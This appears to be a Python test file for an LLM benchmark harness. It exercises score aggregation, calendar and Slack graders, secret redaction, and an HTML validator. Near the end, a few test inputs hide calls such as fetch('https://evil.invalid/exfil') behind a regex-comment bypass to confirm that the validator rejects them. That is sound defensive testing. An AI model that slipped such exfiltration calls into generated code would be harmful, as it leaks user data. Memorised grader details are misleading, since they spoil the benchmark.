        self.assertNotIn("fake_unknown_suite", sc_unk["pillars"])
        self.assertNotIn("benchcad", sc_unk["pillars"])
        sc_bc_ok = aggregate_artifacts(model="m", pack="p", benchcad_doc={"summary": {"state": "scored", "pass_pct": 80.0, "attempts": 24}})
        sc_bc_bad_att = aggregate_artifacts(model="m", pack="p", benchcad_doc={"summary": {"state": "scored", "pass_pct": 80.0, "attempts": "bad"}})
        self.assertIn("benchcad", sc_bc_ok["pillars"])
        self.assertNotIn("benchcad", sc_bc_bad_att["pillars"])

        # Single-stage iq_* extracts pillar score_pct; visual_coding unlinks stale HTML on refusal/error
        m_iq = dorch.Orchestrator._extract_stage_artifact_metrics("iq_gpqa", {"summary": {"composite_index": None}, "pillars": {"gpqa_diamond": {"score_pct": 72.5}}})
        self.assertEqual(m_iq["score_pct"], 72.5)
        from benchmarks.suites import visual_coding as vc
        with tempfile.TemporaryDirectory() as td:
            vdir = Path(td)
            stale_dir = vdir / "voxel_worlds_re"
            stale_dir.mkdir(parents=True, exist_ok=True)
            stale = stale_dir / f"{vc.VOXEL_WORLD_TASKS[0]['id']}.html"
            stale.write_text("<html>stale</html>", encoding="utf-8")
            fake_vc = mock.MagicMock()
            fake_vc.effective_max_tokens.return_value = 512
            fake_vc.chat.return_value = {"content": "", "finish_reason": "content_filter", "completion_tokens": 0, "leaks": 0}
            vc.run_voxel_worlds_re(fake_vc, fast=True, visuals_dir=vdir)
            self.assertFalse(stale.exists())
            stale.write_text("<html>stale2</html>", encoding="utf-8")
            fake_vc.chat.side_effect = RuntimeError("Bearer sk-secret1234567890")
            vr = vc.run_voxel_worlds_re(fake_vc, fast=True, visuals_dir=vdir)
            self.assertFalse(stale.exists())
            self.assertNotIn("sk-secret1234567890", vr["rows"][0]["error"])

        # Dashboard UI includes CLI judges in SUPPORTED_JUDGE_PROVIDERS
        html = (ROOT / "dashboard" / "static" / "index.html").read_text(encoding="utf-8")
        self.assertIn("'cli-claude'", html)
        self.assertIn("'cli-gemini'", html)
        self.assertIn("'cli-codex'", html)


class TestRound7Regressions(unittest.TestCase):
    def test_list_outputs_python_syntax_and_open_re_round7(self) -> None:
        # 1. Verify DockerWorkspace.list_outputs() embedded Python compiles cleanly.
        seen_cmds: list[str] = []
        ws = ds.DockerWorkspace("img")
        ws.exec_shell = lambda cmd, **_kw: (seen_cmds.append(cmd), {"exit": 0, "output": '{"files":[],"truncated":false}'})[1]  # type: ignore[method-assign]
        self.assertEqual(ws.list_outputs(), [])
        snippet = seen_cmds[0].split('python3 -I -c "', 1)[1].split('" 2>/dev/null', 1)[0]
        compile(snippet, "<list_outputs>", "exec")

        # 2. Slack negated phrase & wrong-target escalation rejected; unauthorized-approver rejected.
        self.assertFalse(open_re._has_affirmative_slack({"slack_messages": [{"channel": "#billing-ops", "text": "INV-301 refund was not issued."}]}, "#billing-ops", "INV-301", open_re._REFUND_AFFIRM_RE))
        self.assertFalse(open_re._has_affirmative_slack({"slack_messages": [{"channel": "#security", "text": "TK-301 assigned to support instead of security."}]}, "#security", "TK-301", open_re._ESC_AFFIRM_RE))
        self.assertFalse(open_re._has_approval({"approvals": [{"item_id": "INV-201", "approver": "unauthorized-approver"}]}, "INV-201", allowed_approvers=["emp-1", "vp finance", "manager"]))

        # 3. Calendar UTC range, RSVP question, "no confirmation", and wrong date.
        sc_cal = open_re.CALENDAR_SCENARIOS[0]
        cal_hhmm = sc_cal["target_start"][11:16]
        cal_end_hhmm = sc_cal["target_end"][11:16]
        cal_wrong_date = "2026-03-17" if not sc_cal["target_start"].startswith("2026-03-17") else "2026-03-18"
        ok_ev = {"title": sc_cal["expected_title"], "start_iso": sc_cal["target_start"], "end_iso": sc_cal["target_end"], "attendees": sc_cal["required_attendees"], "room": sc_cal["good_room"]}
        ok_ord = ["list_events", "list_rooms", "list_preferences", "create_event", "send_email"]
        self.assertEqual(open_re._grade_calendar_state(sc_cal, [ok_ev], [{"to": sc_cal["required_attendees"], "subject": sc_cal["expected_title"], "body": f"Confirmed for {cal_hhmm}–{cal_end_hhmm} UTC."}], tool_order=ok_ord)[0], 1.0)
        self.assertEqual(open_re._grade_calendar_state(sc_cal, [ok_ev], [{"to": sc_cal["required_attendees"], "subject": sc_cal["expected_title"], "body": "Meeting confirmed. Can you confirm your attendance?"}], tool_order=ok_ord)[0], 1.0)
        self.assertEqual(open_re._grade_calendar_state(sc_cal, [ok_ev], [{"to": sc_cal["required_attendees"], "subject": sc_cal["expected_title"], "body": "We have no confirmation for this meeting."}], tool_order=ok_ord)[0], 0.8)
        self.assertEqual(open_re._grade_calendar_state(sc_cal, [ok_ev], [{"to": sc_cal["required_attendees"], "subject": sc_cal["expected_title"], "body": f"Confirmed for {cal_wrong_date}T{cal_hhmm}:00Z."}], tool_order=ok_ord)[0], 0.8)

        # 4. max_tokens yields cut in code2video_re & personality_bench_re (even when nonempty!); code2video_re requests 24576 cap.
        fake_c2v = mock.MagicMock()
        fake_c2v.effective_max_tokens.return_value = 512
        fake_c2v.chat.return_value = {"content": "<html>partial", "finish_reason": "max_tokens", "completion_tokens": 512, "leaks": 0}
        self.assertEqual(open_re.run_code2video_re(fake_c2v, fast=True)["rows"][0]["status"], "cut")
        self.assertIn(mock.call(24576), fake_c2v.effective_max_tokens.call_args_list)
        # Nonempty valid HTML truncated with finish_reason='length' must still be 'cut' and NOT saved
        with tempfile.TemporaryDirectory() as td_cut:
            vdir_cut = Path(td_cut)
            fake_c2v.chat.return_value = {"content": _real_code2video_html(), "finish_reason": "length", "completion_tokens": 24576, "leaks": 0}
            r_c2v_cut = open_re.run_code2video_re(fake_c2v, fast=True, visuals_dir=vdir_cut)
            self.assertEqual(r_c2v_cut["rows"][0]["status"], "cut")
            self.assertFalse((vdir_cut / "code2video_re" / f"{open_re.CODE2VIDEO_TASKS[0]['id']}.html").exists())
        fake_pb = mock.MagicMock()
        fake_pb.model = "cand"
        fake_pb.effective_max_tokens.return_value = 256
        fake_pb.chat.return_value = {"content": "", "finish_reason": "max_tokens", "completion_tokens": 256, "leaks": 0}
        self.assertEqual(open_re.run_personality_bench_re(fake_pb, fast=True, judge_client=SimpleNamespace(model="judge"))["rows"][0]["status"], "cut")
        # Nonempty truncated personality response must be 'cut' with finish_reason preserved
        fake_pb.chat.return_value = {"content": "Partial valid text", "finish_reason": "length", "completion_tokens": 256, "leaks": 0}
        with mock.patch.object(open_re, "judge_rubric_criteria", return_value=[True, True, True, True]):
            r_pb_cut = open_re.run_personality_bench_re(fake_pb, fast=True, judge_client=SimpleNamespace(model="judge"))
        self.assertEqual(r_pb_cut["rows"][0]["status"], "cut")
        self.assertEqual(r_pb_cut["rows"][0]["finish_reason"], "length")

    def test_orchestrator_non_summary_speed_receipts_tool_audit_and_compare_containment(self) -> None:
        from dashboard import server as dserver
        # tool_audit passed/total fallback
        m_ta = dorch.Orchestrator._extract_stage_artifact_metrics("tool_audit", {"summary": {"passed": 6, "total": 6}})
        self.assertEqual(m_ta["score_pct"], 100.0)
        # c1_5w / standard_prefill succeed under Orchestrator._run_worker despite lacking top-level summary
        with tempfile.TemporaryDirectory() as td:
            tmp = Path(td)
            store = dstate.DashboardStore(tmp / "s.db")
            reg = dcfg.RigRegistry(tmp / "rigs.json")
            orch = dorch.Orchestrator(reg, store, runs_root=tmp / "runs")
            try:
                r_dir = tmp / "runs" / "r_spd"
                r_dir.mkdir(parents=True, exist_ok=True)
                c1_p = r_dir / "c1.json"
                c1_p.write_text(json.dumps({"model": "m", "workloads": {"PROSE": {}}}), encoding="utf-8")
                pf_p = r_dir / "pf.json"
                pf_p.write_text(json.dumps({"section1_config": {}, "section2_speed": {"depths": []}}), encoding="utf-8")
                store.create_run({"id": "r_spd", "rig_id": "spark-1", "provider": "local", "auth_mode": "none", "transport": "http", "model": "m", "pack": "p", "stages": ["c1_5w", "standard_prefill"], "run_dir": str(r_dir)})
                with mock.patch.object(orch, "_run_subprocess_cmd", side_effect=[(0, str(c1_p), ""), (0, str(pf_p), "")]):
                    orch._run_worker("r_spd", {"id": "spark-1", "provider": "local", "auth_mode": "none"}, mock.MagicMock(is_set=lambda: False))
                rec = store.get_run("r_spd")
                assert rec is not None
                st_map = {s["stage"]: s["status"] for s in rec["stage_progress"]}
                self.assertEqual(st_map, {"c1_5w": "done", "standard_prefill": "done"})

                # _compare_runs resolves relative quant_holdout inside run_dir (actually loaded!) & blocks escape outside allowed roots
                hold_a = r_dir / "holdout.json"
                hold_a.write_text(json.dumps({
                    "schema": "openllms-paired/5", "panel": "holdout",
                    "rows": [{"id": "q1", "status": "pass"}, {"id": "q2", "status": "wrong"}],
                }), encoding="utf-8")
                store.update_run("r_spd", summary={"pillars": {}, "receipt_paths": {"quant_holdout": "holdout.json"}})
                code, body = dserver._compare_runs(store, "r_spd", "r_spd")
                self.assertEqual(code, 200)
                self.assertIsNotNone(body["paired_holdout"])
                outside = tmp / "outside_holdout.json"
                outside.write_text(json.dumps({"schema": "openllms-paired/5", "panel": "holdout", "rows": [{"id": "q1", "status": "pass"}]}), encoding="utf-8")
                store.update_run("r_spd", summary={"pillars": {}, "receipt_paths": {"quant_holdout": str(outside)}})
                code2, body2 = dserver._compare_runs(store, "r_spd", "r_spd")
                self.assertEqual(code2, 200)
                self.assertIsNone(body2["paired_holdout"])
            finally:
                orch.shutdown()
                store.close()

    def test_open_re_v2_round8_regressions(self) -> None:
        # 1. Analyst: unique prompts, split ex_date not blanked, stdout rejects % when allow_percent=False, docstring/print/Store blocked
        self.assertEqual(len({t["prompt"] for t in open_re.ANALYST_TASKS}), 60)
        for t in open_re.ANALYST_TASKS:
            if t["domain"] == "quant_risk":
                splits = json.loads(t["files"]["splits.json"])
                ex_dates = {sp["ex_date"] for sp in splits}
                for ln in t["files"]["prices.csv"].splitlines()[1:]:
                    parts = ln.split(",")
                    if parts[1] in ex_dates:
                        self.assertTrue(parts[3].strip(), f"Blank close on split ex_date {parts[1]} in {t['id']}")
        self.assertFalse(open_re._stdout_confirms_answer(["1.5%"], 1.5, 0.002, allow_percent=False))
        self.assertFalse(open_re._code_references_data('"""prices.csv"""\nprint(1)', ["prices.csv"]))
        self.assertFalse(open_re._code_references_data('print("prices.csv", 1)', ["prices.csv"]))
        self.assertFalse(open_re._code_references_data("listdir = 1\nprint(1)", ["prices.csv"]))
        self.assertTrue(open_re._code_references_data("open('prices.csv').read()", ["prices.csv"]))

        # 2. Automation: unique prompts, revoke_credential missing/PII reason, distinct key revoke Slack, multi-line summary, wrong-target negation
        self.assertEqual(len({s["prompt"] for s in open_re.AUTOMATION_SCENARIOS}), 60)
        sc_ir = next(s for s in open_re.AUTOMATION_SCENARIOS if s["id"] == "auto_sec_ir_01")
        _st_i, disp_i, viol_i = open_re._make_saas_env(sc_ir)
        self.assertIn("error", json.loads(disp_i("revoke_credential", {"key_id": "KEY-LEAK-01"})))
        self.assertIn("guardrail_blocked", disp_i("revoke_credential", {"key_id": "KEY-LEAK-01", "reason": sc_ir["pii_tokens"][0]}))
        self.assertTrue(viol_i)
        self.assertFalse(open_re._has_affirmative_slack({"slack_messages": [{"channel": "#billing-ops", "text": "Refunded INV-999, but INV-OK-01 was not refunded."}]}, "#billing-ops", "INV-OK-01", open_re._REFUND_AFFIRM_RE))
        self.assertFalse(open_re._has_affirmative_slack({"slack_messages": [{"channel": "#security", "text": "Escalated TK-SEC-01 but KEY-LEAK-01 was not revoked."}]}, "#security", "KEY-LEAK-01", open_re._KEY_REVOKE_RE))
        ml_msg = {"slack_messages": [{"channel": "#security", "text": "Incident TK-SEC-01:\n- Escalated to EMP-SEC1\n- Revoked KEY-LEAK-01"}]}
        self.assertTrue(open_re._has_affirmative_slack(ml_msg, "#security", "TK-SEC-01", open_re._ESC_AFFIRM_RE))
        self.assertTrue(open_re._has_affirmative_slack(ml_msg, "#security", "KEY-LEAK-01", open_re._KEY_REVOKE_RE))

        # 3. Calendar: Family 2 has NO open overlap without moving, rejects update_event before discovery & bad room,
        # scans create_event.description & final_text for secret notes, rejects space wrong date / reversed range / question / never confirmed
        sc_mv = next(s for s in open_re.CALENDAR_SCENARIOS if s["id"] == "cal_resched_movable_01")
        pmap = {p["email"]: p for p in sc_mv["prefs"]}
        ny9 = open_re._local_hm_to_utc(sc_mv["target_start"][:10], "09:00", "America/New_York")
        open_without_move = [
            ny9 + open_re.timedelta(minutes=30 * step)
            for step in range(16)
            if open_re._slot_valid_for_prefs(ny9 + open_re.timedelta(minutes=30 * step), ny9 + open_re.timedelta(minutes=30 * step + 60), pmap, sc_mv["required_attendees"], sc_mv["events"])
        ]
        self.assertEqual(open_without_move, [])
        ok_ev_mv = {"title": sc_mv["expected_title"], "start_iso": sc_mv["target_start"], "end_iso": sc_mv["target_end"], "attendees": sc_mv["required_attendees"], "room": sc_mv["good_room"]}
        mv_d = {sc_mv["movable_event_id"]: {"event_id": sc_mv["movable_event_id"], "start_iso": sc_mv["movable_target_start"], "end_iso": sc_mv["movable_target_end"]}}
        self.assertIn("invalid_tool_order", open_re._grade_calendar_state(sc_mv, [ok_ev_mv], [{"to": sc_mv["required_attendees"], "subject": sc_mv["expected_title"], "body": "Confirmed."}], tool_order=["update_event", "list_events", "list_rooms", "list_preferences", "create_event", "send_email"], moved_events=mv_d)[1])
        self.assertIn("leaked_private_note", open_re._grade_calendar_state(sc_mv, [dict(ok_ev_mv, description=sc_mv["secret_notes"][0])], [{"to": sc_mv["required_attendees"], "subject": sc_mv["expected_title"], "body": "Confirmed."}], tool_order=["list_events", "list_rooms", "list_preferences", "update_event", "create_event", "send_email"], moved_events=mv_d)[1])
        # Mentioning rescheduled MOV-* UTC slot alongside primary slot is allowed!
        p_hhmm, p_ehhmm = sc_mv["target_start"][11:16], sc_mv["target_end"][11:16]
        m_hhmm, m_ehhmm = sc_mv["movable_target_start"][11:16], sc_mv["movable_target_end"][11:16]
        ok_em_mv = {"to": sc_mv["required_attendees"], "subject": sc_mv["expected_title"], "body": f"Confirmed for {p_hhmm}–{p_ehhmm} UTC (moved MOV-01 to {m_hhmm}–{m_ehhmm} UTC)."}
        self.assertEqual(open_re._grade_calendar_state(sc_mv, [ok_ev_mv], [ok_em_mv], tool_order=["list_events", "list_rooms", "list_preferences", "update_event", "create_event", "send_email"], moved_events=mv_d)[0], 1.0)
        sc_cal = open_re.CALENDAR_SCENARIOS[0]
        ok_ev0 = {"title": sc_cal["expected_title"], "start_iso": sc_cal["target_start"], "end_iso": sc_cal["target_end"], "attendees": sc_cal["required_attendees"], "room": sc_cal["good_room"]}
        ord0 = ["list_events", "list_rooms", "list_preferences", "create_event", "send_email"]
        c_hhmm, c_ehhmm = sc_cal["target_start"][11:16], sc_cal["target_end"][11:16]
        for bad_body in (
            f"Confirmed for 2026-03-17 {c_hhmm} UTC.",
            f"Confirmed for {c_ehhmm}–{c_hhmm} UTC.",
            "Is this meeting confirmed?",
            "The meeting was never confirmed.",
        ):
            self.assertEqual(open_re._grade_calendar_state(sc_cal, [ok_ev0], [{"to": sc_cal["required_attendees"], "subject": sc_cal["expected_title"], "body": bad_body}], tool_order=ord0)[0], 0.8, bad_body)
        # Nonexistent room on update_event rejected; secret in final_text caught; max_tokens=4096 requested
        fake_c = mock.MagicMock()
        fake_c.effective_max_tokens.return_value = 512
        def _bad_room_and_leak(_s, _u, _t, disp, **_kw):
            r_rm = json.loads(disp("update_event", {"event_id": sc_mv["movable_event_id"], "start_iso": sc_mv["movable_target_start"], "end_iso": sc_mv["movable_target_end"], "room": "NoSuchRoom"}))
            self.assertIn("error", r_rm)
            return {"final_text": f"Note: {sc_cal['secret_notes'][0]}", "turns": 2, "completion_tokens": 10, "leaks": 0, "turn_limit": False, "finish_reason": "stop"}
        fake_c.run_tool_loop.side_effect = _bad_room_and_leak
        res_c = open_re.run_calendar_bench_re(fake_c, fast=True)
        self.assertIn("leaked_private_note", res_c["rows"][0]["hard_fails"])
        self.assertIn(mock.call(4096), fake_c.effective_max_tokens.call_args_list)

        # 4. Code2Video: JS block-close regex bypass, nomodule script, CSS quoted /*, and new Image().src remote URL rejected
        base = _real_code2video_html()
        for bad_doc, exp_r in (
            (base.replace("drawScene(t);", "{} / '/; fetch('https://evil.invalid/exfil'); /' /; drawScene(t);"), "external_dependency"),
            (base.replace("<script>", "<script nomodule>"), "missing_inline_script"),
            (base.replace("</head>", "<style>.a::before{content:'/*';} body{background:url('https://evil.invalid/x.png');}</style></head>"), "external_dependency"),
            (base.replace("drawScene(t);", "const im = new Image(); im.src = 'https://evil.invalid/x.png'; drawScene(t);"), "external_dependency"),
        ):
            ok_v, r_v, _i = open_re._check_code2video_html(bad_doc)
            self.assertFalse(ok_v, bad_doc[:100])
            self.assertEqual(r_v, exp_r, f"{r_v} != {exp_r}")


if __name__ == "__main__":
    unittest.main()
